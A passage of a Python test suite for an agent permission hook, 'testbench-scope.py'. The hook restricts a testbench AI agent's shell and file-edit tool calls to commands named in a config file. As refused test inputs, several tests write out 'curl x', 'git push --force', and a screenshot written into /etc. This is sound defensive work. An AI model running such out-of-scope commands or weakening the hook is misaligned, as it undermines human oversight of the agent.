    def test_with_no_config_at_all_reads_still_pass(self):
        done = self.run_hook('ls', None, old_python=True)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_a_section_of_the_wrong_shape_does_not_open_the_hook(self):
        for config in ({'agents': {'testbench': ['x']}}, {'agents': ['x']}, ['x'],
                       {'agents': {'testbench': {'scripts': 'evidence.py',
                                                 'deviceCli': {'agent-device': 1},
                                                 'buildCommands': 'curl'}}}):
            with self.subTest(config=config):
                done = self.run_hook('git push --force', json_config=config)
                self.assertEqual(done.returncode, 2, done.stderr)
                self.assertEqual(self.run_hook('curl x', json_config=config).returncode, 2)


class TestTheConfigIsRead(InstalledHook):
    CONFIG = ('[agents.testbench]\ntracker = "github"\n'
              'scripts = ["aiOS/tools/testbench/evidence.py"]\n'
              'buildCommands = ["flutter"]\n'
              'deviceCli = ["agent-device", "/opt/tools/agent-device"]\n'
              'wipeSerials = ["TESTPHONE1"]\n'
              'appIds = ["com.example.app"]\n'
              'setupScripts = ["aiOS/tools/backend/access_code.py --driver tb --json"]\n')

    SETUP = ('aiOS/tools/backend/access_code.py',)

    def test_a_blank_setup_entry_is_skipped(self):
        config = '[agents.testbench]\ntracker = "github"\nsetupScripts = ["", "  "]\n'
        done = self.run_hook('python3 tool.py', config)
        self.assertEqual(done.returncode, 2, done.stderr)
        self.assertIn('setup scripts exactly as listed', done.stderr)
        self.assertNotIn('Traceback', done.stderr)

    def test_exact_options_are_read_from_the_config_and_filtered(self):
        # Only long options that are not themselves refused: a short option, an option
        # that points elsewhere, an empty string and a non-string are dropped.
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            (root / '.claude' / 'hooks').mkdir(parents=True)
            (root / 'aiOS').mkdir()
            hook = root / '.claude' / 'hooks' / 'testbench-scope.py'
            shutil.copy(HOOKS_DIR / 'testbench-scope.py', hook)
            (root / 'aiOS' / 'aios.config.toml').write_text(
                '[agents.testbench]\ntracker = "github"\n'
                'exactOptions = ["--project", "-C", "--prefix", "--project-dir", "", 1]\n',
                encoding='utf-8')
            scope = runpy.run_path(str(hook), run_name='exact_options_probe')
        self.assertEqual(scope['EXACT_OPTIONS'], ('--project',))

    def test_local_rules_is_read_from_the_config(self):
        with tempfile.TemporaryDirectory() as tmp:
            pad = pathlib.Path(tmp).resolve() / 'scratchpad'
            pad.mkdir()
            for line, code in (('', 0), ('localRules = false\n', 0),
                               ('localRules = true\n', 2), ('localRules = "yes"\n', 2)):
                with self.subTest(line=line):
                    done = self.run_hook(f'cd {pad} && agent-device open x', self.CONFIG + line)
                    self.assertEqual(done.returncode, code, done.stderr)

    def test_each_key_grants_what_it_names_and_nothing_more(self):
        with tempfile.TemporaryDirectory() as tmp:
            pad = pathlib.Path(tmp).resolve() / 'scratchpad'
            pad.mkdir()
            for command in (f'cd {pad} && agent-device open x',
                            f'cd {pad} && /opt/tools/agent-device snapshot'):
                with self.subTest(command=command):
                    done = self.run_hook(command, self.CONFIG)
                    self.assertEqual(done.returncode, 0, done.stderr)
        # `flutter` is granted, but only in a scratchpad worktree, never at the repo root.
        for command in ('adb -s TESTPHONE1 uninstall com.example.app',
                        'python3 aiOS/tools/backend/access_code.py --driver tb --json'):
            with self.subTest(command=command):
                done = self.run_hook(command, self.CONFIG, files=self.SETUP)
                self.assertEqual(done.returncode, 0, done.stderr)
        for command in ('npm install', 'adb devices', 'agent-device screenshot /etc/x.png',
                        'flutter --version', 'adb -s OTHER1 uninstall com.example.app',
                        'python3 aiOS/tools/backend/access_code.py --driver x --json'):
            with self.subTest(command=command):
                self.assertEqual(
                    self.run_hook(command, self.CONFIG, files=self.SETUP).returncode, 2)


#: What `testbench-scope.py` copies, unchanged, from `inspector-scope.py`.
SHARED = ('_config', '_names', 'ALLOWED_HEADS', 'HEAD_REFUSED_OPTIONS', 'SED_PRINT',
          'GIT_READONLY', 'GIT_VALUE_OPTIONS', 'GIT_REFUSED_OPTIONS', 'GIT_BRANCH_READ',
          'GIT_REMOTE_READ', 'GIT_GLOBAL_FLAGS', 'GIT_CONFIG_READ', 'GIT_CONFIG_READ_VERBS',
          'GIT_CONFIG_MODIFIERS', 'MULTILINE_HEADS', 'GIT_REMOTE_VALUE_OPTIONS',
          'GIT_REMOTE_FLAGS', 'NETWORK_REMOTE', 'GIT_WORKTREE_OK', 'ENV_ASSIGN',
          'ALLOWED_OPERATORS', 'OPERATORS', 'EXPANSION_CHARS', 'ASSIGNMENT_NAME', '_Reject',
          '_lex', '_expand_tilde', '_harmless_redirect', '_file_redirect', 'commands',
          'commands_and_joins', 'commands_joins_and_writes', '_resolve', '_land', '_within',
          '_registered_roots', '_abbreviates', '_git_globals', '_remote_names',
          'FIND_VALUES', 'FIND_TESTS', 'SORT_SHORT', 'SORT_LONG', 'UNIQ_VALUES', 'UNIQ_SHORT',
          'UNIQ_LONG', 'GREP_SHORT', 'GREP_VALUES', 'GREP_LONG', 'RG_SHORT', 'RG_VALUES',
          'RG_LONG', 'OPTION_LISTS', '_unlisted_option', '_unlisted_find_predicate',
          'refuse_head', 'BUILD_ELSEWHERE', '_points_elsewhere', '_path_pieces', 'LISTINGS', '_links_out', '_worktree_action',
          'TEMP_ROOT', 'SESSION_ID', '_scratchpad_spelling', 'in_scratchpad',
          'scratchpad_folder')


def top_level_sources(filename: str) -> dict[str, str]:
    """Each top-level function, class and assignment of a hook, by name, as written."""
    text = (HOOKS_DIR / filename).read_text(encoding='utf-8')
    out = {}
    for node in ast.parse(text).body:
        name = getattr(node, 'name', None)
        if isinstance(node, (ast.Assign, ast.AnnAssign)):
            target = node.targets[0] if isinstance(node, ast.Assign) else node.target
            name = target.id if isinstance(target, ast.Name) else None
        if name:
            out[name] = ast.get_source_segment(text, node)
    return out


class TestTheReaderIsTheInspectors(unittest.TestCase):
    """A copy, not an import, so each hook stands alone and a crash still refuses. This
    test keeps it a copy: a fix to the inspector's reader that misses this one fails here."""

    def test_every_shared_definition_matches_the_inspectors_word_for_word(self):
        mine = top_level_sources('testbench-scope.py')
        theirs = top_level_sources('inspector-scope.py')
        for name in SHARED:
            with self.subTest(name=name):
                self.assertIn(name, theirs, 'gone from inspector-scope.py: drop it here too')
                self.assertEqual(mine.get(name), theirs[name],
                                 f'{name} differs from inspector-scope.py — change both')



class TestWiring(unittest.TestCase):
    """The hook only runs if settings.json points at it, on the right event, for every
    tool it polices. It shares the other scope hooks' matcher: each self-gates on
    `agent_type`, so all can watch every call."""

    def setUp(self):
        self.settings = settings()
        if self.settings is None:
            self.skipTest('no .claude/settings.json — the hooks are not wired in this repo')
        if 'testbench-scope.py' not in json.dumps(self.settings.get('hooks', {})):
            self.skipTest('testbench-scope.py is not wired in this repo')

    def test_registered_on_pretooluse_and_not_on_stop(self):
        hooks = self.settings.get('hooks', {})
        self.assertIn('testbench-scope.py', json.dumps(hooks.get('PreToolUse', [])))
        self.assertNotIn('testbench-scope.py', json.dumps(hooks.get('Stop', [])))

    def test_the_matcher_covers_every_tool_the_hook_polices(self):
        matchers = [entry.get('matcher', '') for entry in self.settings['hooks']['PreToolUse']
                    if 'testbench-scope.py' in json.dumps(entry)]
        self.assertTrue(matchers, 'testbench-scope.py is not registered')
        for tool in ('Bash', 'Write', 'Edit', 'NotebookEdit'):
            self.assertTrue(any(_selects(m, tool) for m in matchers), f'{tool} is not matched')


if __name__ == '__main__':
    unittest.main(verbosity=2)
